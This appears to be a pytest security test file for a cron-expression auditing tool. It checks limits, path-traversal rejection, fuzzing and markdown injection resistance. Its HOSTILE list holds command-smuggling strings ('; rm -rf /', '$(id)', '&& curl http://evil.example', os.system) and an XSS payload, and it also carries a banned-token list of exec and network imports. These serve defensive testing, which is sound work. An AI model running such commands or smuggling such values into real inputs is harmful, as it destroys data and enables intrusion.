"""Adversarial security tests: caps, injection, path safety, fuzz.

Everything here must surface as a clean finding/exit-code, never a
crash, a hang, or unintended behaviour.
"""

import datetime as _dt
import os
import random
import string

import pytest

from cronscope.audit import audit_expression, resolve_tz
from cronscope.dialect import MAX_EXPR_LEN, MAX_JOBS, MAX_STEP
from cronscope.mini_yaml import ScheduleError, parse_schedule_text
from cronscope.parser import ParseError, parse
from cronscope.simulate import next_runs

UTC = _dt.timezone.utc
NOW = _dt.datetime(2026, 1, 15, tzinfo=UTC)

HOSTILE = [
    "__import__('os').system('id') * * * *",
    "0 0 * * *; rm -rf /",
    "$(id) * * * *",
    "0 0 * * * && curl http://evil.example",
    "' OR 1=1 -- * * * *",
    "0 0 * * 0\n0 0 * * 1",                    # newline inside
    "\t0 0 * * *",                             # tab
    "0 0 * * * \x1b[31mred",
    "99999999999 0 * * *",
    "0 0 */999999999 * *",
    "*" * 200,
    "0 0 * * " + "9,9,9,9," * 40,
]


@pytest.mark.parametrize("expr", HOSTILE)
def test_hostile_inputs_become_clean_errors(expr):
    try:
        expr_obj = parse(expr)
    except ParseError as err:
        assert err.code in ("P01", "P02", "P03", "P04", "P05", "P06", "P07", "P08")
        return
    # If it (unexpectedly) parses, the audit must still be clean-shape
    a = audit_expression(expr, tz_name="UTC", now=NOW)
    assert a.verdict in ("HEALTHY", "CAUTION", "RISKY", "BROKEN")


def test_audit_never_crashes_on_hostile():
    for expr in HOSTILE:
        a = audit_expression(expr, tz_name="UTC", now=NOW)
        assert a.verdict in ("HEALTHY", "CAUTION", "RISKY", "BROKEN")


def test_step_cap():
    with pytest.raises(ParseError):
        parse("0 0 */%d * *" % (MAX_STEP + 1))


def test_next_runs_n_is_clamped(fixed_now):
    tz, _ = resolve_tz("UTC")
    runs = next_runs(parse("* * * * *"), tz, now=fixed_now, n=500_000,
                     horizon_days=366)
    assert len(runs) <= 1000


def test_horizon_is_clamped(fixed_now):
    tz, _ = resolve_tz("UTC")
    runs = next_runs(parse("0 0 1 1 *"), tz, now=fixed_now, n=1,
                     horizon_days=999_999)
    # horizon clamps to 366 days: 2027-01-01 is inside, so one fire
    assert len(runs) == 1
    assert runs[0].instant.year == 2027


def test_timezones_reject_paths():
    for bad in ("/etc/passwd", "..", "Europe/../etc", "Asia/../../home",
                "/Europe/Berlin"):
        with pytest.raises(ValueError):
            resolve_tz(bad)


def test_timezones_reject_unknown():
    with pytest.raises(ValueError):
        resolve_tz("No/Such_Zone_1234")


def test_timezones_reject_non_string():
    with pytest.raises(ValueError):
        resolve_tz(12345)
    with pytest.raises(ValueError):
        resolve_tz("x" * 200)


def test_schedule_file_size_cap(tmp_path):
    big = tmp_path / "big.yaml"
    big.write_text("jobs:\n  - name: a\n    expr: '0 0 * * *'\n" + "#" * 70000)
    with pytest.raises(ScheduleError):
        audit_file_path = str(big)
        from cronscope.multijob import audit_file
        audit_file(audit_file_path, now=NOW)


def test_schedule_jobs_cap(tmp_path):
    lines = ["jobs:"]
    for i in range(MAX_JOBS + 1):
        lines.append("  - name: j%d" % i)
        lines.append("    expr: '0 0 * * *'")
    with pytest.raises(ScheduleError):
        parse_schedule_text("\n".join(lines))


def test_no_network_or_exec_imports_in_engine():
    engine_dir = os.path.join(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))), "cronscope")
    banned = ("import socket", "import urllib", "import http",
              "import requests", "import subprocess", "eval(", "exec(",
              "__import__", "os.system", "popen")
    for fname in sorted(os.listdir(engine_dir)):
        if not fname.endswith(".py") or fname == "selfcheck.py":
            continue
        body = open(os.path.join(engine_dir, fname), encoding="utf-8").read()
        for token in banned:
            assert token not in body, "%s contains %r" % (fname, token)


def test_fuzz_500_expressions_never_crash():
    rng = random.Random(42)
    alphabet = string.ascii_letters + string.digits + "*/,-?LW# \t."
    codes_seen = set()
    for _ in range(500):
        expr = "".join(rng.choice(alphabet)
                       for _ in range(rng.randint(1, 120)))
        try:
            parse(expr)
        except ParseError as err:
            codes_seen.add(err.code)
        except Exception as err:  # noqa: BLE001 - any other exception is a bug
            pytest.fail("parse(%r) raised %r" % (expr, err))
    assert codes_seen  # the corpus must include real failures


def test_fuzz_500_audits_never_crash():
    rng = random.Random(7)
    alphabet = string.ascii_letters + string.digits + "*/,-?LW#"
    for _ in range(500):
        expr = "".join(rng.choice(alphabet)
                       for _ in range(rng.randint(1, 60)))
        a = audit_expression(expr, tz_name="UTC", now=NOW, n_next=2,
                             horizon_days=30)
        assert a.verdict in ("HEALTHY", "CAUTION", "RISKY", "BROKEN")


def test_long_expr_cap_boundary():
    ok = "0 9 * * MON"           # 12 chars - fine
    parse(ok)
    with pytest.raises(ParseError) as e:
        parse("0 9 * * MON-" + "9" * (MAX_EXPR_LEN))
    assert e.value.code == "P07"


def test_report_injection_resists_markdown():
    """A hostile expression surfaces verbatim as evidence text with a
    BROKEN verdict - it is never interpreted, only displayed."""
    hostile = "0 9 * * MON] [xss](javascript:alert(1)"
    a = audit_expression(hostile, tz_name="UTC", now=NOW)
    assert a.verdict == "BROKEN"
    from cronscope.report import render_markdown
    md = render_markdown(a)
    assert md
    # displayed as evidence text only (the string appears verbatim)
    assert "MON]" in md


def test_legacy_timezone_aliases_resolve():
    from cronscope.audit import resolve_tz
    tz, name = resolve_tz("Asia/Calcutta")
    probe = _dt.datetime(2026, 1, 15, 12, 0, tzinfo=tz)
    assert probe.utcoffset() == _dt.timedelta(hours=5, minutes=30)
    assert name == "Asia/Calcutta"      # caller's spelling preserved


def test_legacy_alias_case_insensitive():
    from cronscope.audit import resolve_tz
    tz, _ = resolve_tz("EUROPE/Kiev")
    probe = _dt.datetime(2026, 1, 15, 12, 0, tzinfo=tz)
    assert probe.utcoffset() == _dt.timedelta(hours=2)   # EET winter


def test_canonical_names_still_resolve():
    from cronscope.audit import resolve_tz
    tz, _ = resolve_tz("Asia/Kolkata")
    probe = _dt.datetime(2026, 1, 15, 12, 0, tzinfo=tz)
    assert probe.utcoffset() == _dt.timedelta(hours=5, minutes=30)
